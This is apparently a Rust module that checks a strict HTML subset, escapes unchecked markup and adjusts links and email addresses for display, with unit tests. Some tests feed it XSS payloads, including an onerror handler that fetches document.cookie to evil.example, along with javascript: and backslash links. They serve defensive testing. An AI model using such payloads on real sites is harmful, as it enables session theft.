//! Formatted text: a small, strict HTML subset.
//!
//! Allowed elements and where they may appear:
//!
//! | Element | Attributes | Allowed in |
//! |---|---|---|
//! | `p`, `h2`, `h3`, `h4` | none | top level, `blockquote`, `li` |
//! | `ul`, `ol` | none | top level, `blockquote`, `li` |
//! | `li` | none | `ul`, `ol` only |
//! | `blockquote` | none | top level |
//! | `strong`, `em` | none | inside a block or `li` |
//! | `a` | `href` (required: `https:`, `http:`, `mailto:`, `tel:`, `/` or `#`) | inside a block or `li`, not inside another `a` |
//! | `br` | none (void, `<br>` or `<br/>`) | inside a block or `li` |
//!
//! Text must sit inside a block. Entities: `&amp; &lt; &gt; &quot; &#39; &nbsp;` and numeric
//! references. No comments, scripts, styles, classes or other attributes. `h1` is the page
//! title's, so it is not allowed here. Anything stored has passed [`check`], so templates can
//! output it as is.

const BLOCKS: &[&str] = &["p", "h2", "h3", "h4", "ul", "ol", "blockquote"];
const INLINE: &[&str] = &["strong", "em", "a"];

/// The visible text of a valid fragment, with blocks separated by newlines.
#[derive(Debug, PartialEq)]
pub struct Checked {
    pub text: String,
}

pub fn check(input: &str) -> Result<Checked, String> {
    let mut stack: Vec<&str> = Vec::new();
    let mut text = String::new();
    let mut rest = input;
    while !rest.is_empty() {
        if let Some(after) = rest.strip_prefix('<') {
            let end = after
                .find('>')
                .ok_or("A tag is not closed with >.".to_string())?;
            let tag = &after[..end];
            rest = &after[end + 1..];
            if let Some(name) = tag.strip_prefix('/') {
                let name = name.trim_end();
                match stack.pop() {
                    Some(open) if open == name => {
                        if BLOCKS.contains(&name) || name == "li" {
                            text.push('\n');
                        }
                    }
                    Some(open) => {
                        return Err(format!("</{name}> closes <{open}>, which is not allowed."));
                    }
                    None => return Err(format!("</{name}> has no opening tag.")),
                }
                continue;
            }
            let (name, attrs, self_closing) = split_tag(tag)?;
            // Settings › Text formats can turn groups of these off.
            if let Some(why) = crate::settings::runtime::format_refused(name) {
                return Err(why.into());
            }
            let parent = stack.last().copied();
            check_placement(name, parent, &stack)?;
            match name {
                "a" => check_link_attrs(attrs)?,
                _ if !attrs.trim().is_empty() => {
                    return Err(format!("<{name}> cannot have attributes."));
                }
                _ => {}
            }
            if name == "br" {
                text.push('\n');
                continue;
            }
            if self_closing {
                return Err(format!("<{name}/> is not allowed; use <{name}></{name}>."));
            }
            stack.push(name);
        } else {
            let next = rest.find('<').unwrap_or(rest.len());
            let chunk = &rest[..next];
            rest = &rest[next..];
            let decoded = decode_entities(chunk)?;
            if !decoded.trim().is_empty() {
                match stack.last() {
                    None => return Err("Text must be inside a paragraph, heading or list.".into()),
                    Some(&"ul") | Some(&"ol") => {
                        return Err("Text in a list must be inside a list item.".into());
                    }
                    Some(&"blockquote") => {
                        return Err("Text in a quote must be inside a paragraph.".into());
                    }
                    _ => {}
                }
            }
            text.push_str(&decoded);
        }
    }
    if let Some(open) = stack.last() {
        return Err(format!("<{open}> is not closed."));
    }
    Ok(Checked { text })
}

fn split_tag(tag: &str) -> Result<(&str, &str, bool), String> {
    let (tag, self_closing) = match tag.strip_suffix('/') {
        Some(t) => (t, true),
        None => (tag, false),
    };
    let name_end = tag
        .find(|c: char| c.is_ascii_whitespace())
        .unwrap_or(tag.len());
    let name = &tag[..name_end];
    if name.is_empty() || name.starts_with('!') || name.starts_with('?') {
        return Err("Comments and declarations are not allowed.".into());
    }
    let name = ALLOWED
        .iter()
        .copied()
        .find(|a| *a == name)
        .ok_or_else(|| format!("<{name}> is not allowed in formatted text."))?;
    Ok((name, &tag[name_end..], self_closing))
}

const ALLOWED: &[&str] = &[
    "p",
    "h2",
    "h3",
    "h4",
    "ul",
    "ol",
    "li",
    "blockquote",
    "strong",
    "em",
    "a",
    "br",
];

fn check_placement(name: &str, parent: Option<&str>, stack: &[&str]) -> Result<(), String> {
    let ok = match name {
        "li" => matches!(parent, Some("ul") | Some("ol")),
        "blockquote" => parent.is_none(),
        _ if BLOCKS.contains(&name) => matches!(parent, None | Some("blockquote") | Some("li")),
        _ => {
            // Inline: inside a text block or list item, never directly in a list or quote.
            let in_text = matches!(
                parent,
                Some("p" | "h2" | "h3" | "h4" | "li" | "strong" | "em" | "a")
            );
            in_text && !(name == "a" && stack.contains(&"a"))
        }
    };
    if ok {
        Ok(())
    } else if INLINE.contains(&name) || name == "br" {
        Err(format!(
            "<{name}> must be inside a paragraph, heading or list item."
        ))
    } else {
        Err(format!(
            "<{name}> is not allowed inside {}.",
            parent.map_or("the top level".to_string(), |p| format!("<{p}>"))
        ))
    }
}

fn check_link_attrs(attrs: &str) -> Result<(), String> {
    let attrs = attrs.trim();
    let value = attrs
        .strip_prefix("href=\"")
        .and_then(|v| v.strip_suffix('"'))
        .filter(|v| !v.contains('"') && !v.contains('<'))
        .ok_or("A link needs one attribute, href=\"...\", and nothing else.")?;
    let href = decode_entities(value)?;
    if safe_href(&href) {
        Ok(())
    } else {
        Err(format!(
            "The link address {href} must start with https://, http://, mailto:, tel:, / or #."
        ))
    }
}

/// `input` as it goes into a page: as it is when it passes [`check`], escaped when it does
/// not. Everything stored was checked when it was saved, so this changes nothing for it.
/// It is the second lock: a value that reached the database another way (a field that was
/// plain text when it was written, an imported configuration) shows as text, never runs.
pub fn trusted(input: &str) -> std::borrow::Cow<'_, str> {
    if check(input).is_ok() {
        std::borrow::Cow::Borrowed(input)
    } else {
        std::borrow::Cow::Owned(escape(input))
    }
}

/// Formatted text as visitors get it ([`trusted`]), with a class on each paragraph that is one
/// link and nothing else: `<p class="link-alone">`, for a stylesheet to draw as a call to
/// action. A link to an email address whose words are the address may break before its `@`
/// ([`email_words`]). What is stored has no classes and no breaks and stays as it is.
pub fn drawn(input: &str) -> std::borrow::Cow<'_, str> {
    let html = trusted(input);
    // Text without a link is passed on untouched.
    if !html.contains("<a ") {
        return html;
    }
    let mut out = String::with_capacity(html.len() + 32);
    let mut rest = html.as_ref();
    while let Some(i) = rest.find("<p>") {
        let (before, p) = rest.split_at(i);
        out.push_str(before);
        let Some(end) = p.find("</p>") else {
            rest = p;
            break;
        };
        out.push_str(if one_link(&p[3..end]) {
            "<p class=\"link-alone\">"
        } else {
            "<p>"
        });
        out.push_str(&p[3..end]);
        rest = &p[end..];
    }
    out.push_str(rest);
    std::borrow::Cow::Owned(email_breaks(out))
}

/// An email address as the words of a page: escaped, with a `<wbr>` before its `@`, so one that
/// is too long for a narrow screen breaks there and not inside a name. Whoever copies it gets
/// the plain address.
pub(super) fn email_words(address: &str) -> String {
    match address.rsplit_once('@') {
        Some((name, host)) => format!("{}<wbr>@{}", escape(name), escape(host)),
        None => escape(address),
    }
}

/// A link to write to an email address, with the address as its words.
pub fn email_link(address: &str) -> String {
    format!(
        "<a href=\"mailto:{}\">{}</a>",
        escape(address),
        email_words(address)
    )
}

/// Drawn HTML with its email addresses in one piece again, for whoever reads the HTML as data
/// (the public API, MCP).
pub fn without_email_breaks(html: String) -> String {
    if html.contains("<wbr>@") {
        html.replace("<wbr>@", "@")
    } else {
        html
    }
}

/// Formatted text with the break of [`email_words`] in each link to an email address whose
/// words are the address itself, and nothing else.
fn email_breaks(html: String) -> String {
    const LINK: &str = "<a href=\"mailto:";
    if !html.contains(LINK) {
        return html;
    }
    let mut out = String::with_capacity(html.len() + 16);
    let mut rest = html.as_str();
    while let Some(i) = rest.find(LINK) {
        let (before, link) = rest.split_at(i + LINK.len());
        out.push_str(before);
        rest = link;
        let Some((address, after)) = link.split_once("\">") else {
            continue;
        };
        // Both are escaped the same way. A subject may follow the address.
        let address = address.split('?').next().unwrap_or("");
        let words = after.split('<').next().unwrap_or("");
        if words == address
            && after[words.len()..].starts_with("</a>")
            && let Some(at) = words.rfind('@')
        {
            let at = link.len() - after.len() + at;
            out.push_str(&link[..at]);
            out.push_str("<wbr>");
            rest = &link[at..];
        }
    }
    out.push_str(rest);
    out
}

/// Whether a paragraph's content is one link, plain, bold or italic.
fn one_link(inner: &str) -> bool {
    let mut s = inner.trim();
    for (open, close) in [("<strong>", "</strong>"), ("<em>", "</em>")].repeat(2) {
        if let Some(x) = s.strip_prefix(open).and_then(|x| x.strip_suffix(close)) {
            s = x.trim();
        }
    }
    s.starts_with("<a ") && s.strip_suffix("</a>").is_some_and(|x| !x.contains("</a>"))
}

pub fn safe_href(href: &str) -> bool {
    // Browsers drop tabs and newlines from an address and read `\` as `/`, so `/\evil.example`
    // and `/<tab>/evil.example` would leave the site: neither belongs in an address.
    if href.contains('\\') || href.chars().any(|c| c.is_control()) {
        return false;
    }
    let lower = href.trim_start().to_ascii_lowercase();
    ["https://", "http://", "mailto:", "tel:"]
        .iter()
        .any(|p| lower.starts_with(p) && lower.len() > p.len())
        || (lower.starts_with('/') && !lower.starts_with("//"))
        || lower.starts_with('#')
}

pub(crate) fn decode_entities(s: &str) -> Result<String, String> {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(i) = rest.find('&') {
        out.push_str(&rest[..i]);
        let after = &rest[i + 1..];
        let end = after
            .find(';')
            .filter(|e| *e <= 10)
            .ok_or("Write & as &amp;.")?;
        let ent = &after[..end];
        let ch = match ent {
            "amp" => '&',
            "lt" => '<',
            "gt" => '>',
            "quot" => '"',
            "#39" | "apos" => '\'',
            "nbsp" => '\u{a0}',
            _ => {
                let n = if let Some(hex) = ent.strip_prefix("#x").or(ent.strip_prefix("#X")) {
                    u32::from_str_radix(hex, 16).ok()
                } else if let Some(dec) = ent.strip_prefix('#') {
                    dec.parse().ok()
                } else {
                    None
                };
                n.and_then(char::from_u32)
                    .ok_or_else(|| format!("&{ent}; is not an entity we accept."))?
            }
        };
        out.push(ch);
        rest = &after[end + 1..];
    }
    out.push_str(rest);
    Ok(out)
}

/// Percent-encode a query value (as `admin::gate::enc`).
pub fn enc(s: &str) -> String {
    url::form_urlencoded::byte_serialize(s.as_bytes()).collect()
}

/// Escapes text for HTML element content and double-quoted attributes.
pub fn escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 8);
    for c in s.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#39;"),
            _ => out.push(c),
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_link_on_its_own_line_is_marked_when_drawn() {
        let alone = "<p class=\"link-alone\">";
        for link in [
            "<a href=\"/a\">Apply</a>",
            "<strong><a href=\"/a\">Apply</a></strong>",
            "<a href=\"/a\"><strong>Apply</strong></a>",
            "<em><strong><a href=\"/a\">Apply</a></strong></em>",
            " <a href=\"/a\">Apply <em>now</em></a> ",
        ] {
            assert_eq!(
                drawn(&format!("<p>First.</p><p>{link}</p><h2>Then</h2>")),
                format!("<p>First.</p>{alone}{link}</p><h2>Then</h2>")
            );
        }
        for not in [
            "<p>See <a href=\"/a\">Apply</a></p>",
            "<p><a href=\"/a\">Apply</a>.</p>",
            "<p><a href=\"/a\">One</a> <a href=\"/b\">Two</a></p>",
            "<p><strong><a href=\"/a\">One</a></strong> or <strong><a href=\"/b\">Two</a></strong></p>",
            "<p><strong>Bold</strong></p>",
            "<ul><li><a href=\"/a\">Apply</a></li></ul>",
            "<p></p>",
        ] {
            assert_eq!(drawn(not), not);
        }
        assert_eq!(
            drawn(&format!(
                "<ul><li><p>{}</p></li></ul>",
                "<a href=\"/a\">Apply</a>"
            )),
            format!("<ul><li>{alone}<a href=\"/a\">Apply</a></p></li></ul>")
        );
        // Anything that would not pass the check is text, as before.
        assert_eq!(drawn("<p><b>x"), escape("<p><b>x"));
    }

    /// What was not checked on the way in is text on the way out.
    #[test]
    fn an_address_that_is_a_links_words_may_break_before_its_at() {
        let link = |words: &str| {
            format!("<p>Write to <a href=\"mailto:town.clerk@town.example\">{words}</a>.</p>")
        };
        let plain = link("town.clerk@town.example");
        let shown = drawn(&plain).into_owned();
        assert_eq!(shown, link("town.clerk<wbr>@town.example"));
        assert_eq!(without_email_breaks(shown), plain);
        // Two in a paragraph, one with a subject; and one alone, as a call to action.
        assert_eq!(
            drawn(
                "<p><a href=\"mailto:a@b.example\">a@b.example</a> or <a href=\"mailto:c@d.example?subject=Bins\">c@d.example</a></p><p><a href=\"mailto:a@b.example\">a@b.example</a></p>"
            ),
            "<p><a href=\"mailto:a@b.example\">a<wbr>@b.example</a> or <a href=\"mailto:c@d.example?subject=Bins\">c<wbr>@d.example</a></p><p class=\"link-alone\"><a href=\"mailto:a@b.example\">a<wbr>@b.example</a></p>"
        );
        // Other words, another address, or none in a link: as written.
        for same in [
            link("Email the clerk"),
            link("Email town.clerk@town.example"),
            link("other@town.example"),
            link("<strong>town.clerk@town.example</strong>"),
            "<p>town.clerk@town.example, or <a href=\"/contact\">a@b.example</a></p>".into(),
        ] {
            assert_eq!(drawn(&same), same);
        }
        assert_eq!(email_words("a&b@c.example"), "a&amp;b<wbr>@c.example");
        assert_eq!(email_words("no address"), "no address");
    }

    #[test]
    fn unchecked_markup_is_shown_as_text() {
        let good = "<p>Open <strong>8 to 4</strong>. <a href=\"/hours\">Hours</a></p>";
        assert_eq!(trusted(good), good);
        for bad in [
            "<img src=x onerror=\"fetch('//evil.example/'+document.cookie)\">",
            "<script>alert(1)</script>",
            "<p onclick=\"x()\">Hi</p>",
            "<p><a href=\"javascript:alert(1)\">x</a></p>",
            "Plain words & no block",
            "<p><a href=\"/\\evil.example\">x</a></p>",
        ] {
            let out = trusted(bad);
            assert!(!out.contains('<'), "{bad} -> {out}");
        }
    }

    #[test]
    fn accepts_the_subset() {
        let ok = [
            "<p>Hello <strong>there</strong> &amp; <em>welcome</em>.</p>",
            "<h2>Fees</h2><ul><li>One</li><li><a href=\"/permits\">Two</a></li></ul>",
            "<blockquote><p>Quoted<br>line</p></blockquote>",
            "<ol><li><p>Para in item</p><ul><li>nested</li></ul></li></ol>",
            "<p><a href=\"mailto:x@example.org\">Mail</a> <a href=\"https://a.b/?x=1&amp;y=2\">x</a></p>",
            "",
            "\n<p>x</p>\n",
        ];
        for s in ok {
            assert!(check(s).is_ok(), "{s}: {:?}", check(s));
        }
        assert_eq!(
            check("<p>a &amp; b</p><p>c</p>").unwrap().text,
            "a & b\nc\n"
        );
    }

    #[test]
    fn rejects_everything_else() {
        let bad = [
            "<script>alert(1)</script>",
            "<p onclick=\"x\">a</p>",
            "<p class=\"x\">a</p>",
            "<a href=\"javascript:alert(1)\">x</a>",
            "<p><a href=\"javascript:alert(1)\">x</a></p>",
            "<p><a href=\"//evil.example\">x</a></p>",
            "<p>unclosed",
            "<p>a</em>",
            "loose text",
            "<ul>text</ul>",
            "<li>x</li>",
            "<p><p>x</p></p>",
            "<h1>Title</h1>",
            "<!-- c --><p>x</p>",
            "<p>a & b</p>",
            "<p><a href=\"/x\"><a href=\"/y\">x</a></a></p>",
            "<p><img src=x></p>",
            "<strong>x</strong>",
        ];
        for s in bad {
            assert!(check(s).is_err(), "{s} should be rejected");
        }
    }
}
